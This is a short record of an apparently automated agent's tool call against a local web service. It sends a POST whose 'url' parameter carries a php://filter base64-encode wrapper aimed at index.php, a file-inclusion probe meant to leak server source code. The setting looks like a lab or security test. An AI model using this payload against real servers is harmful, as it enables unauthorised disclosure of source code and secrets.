# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when HTTP 200 returned; check response body for base64-encoded content or phpinfo output indicating file inclusion","directly_call_identifier":"test_sku_url_php_filter_wrapper","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"url=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex.php","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"}}
```

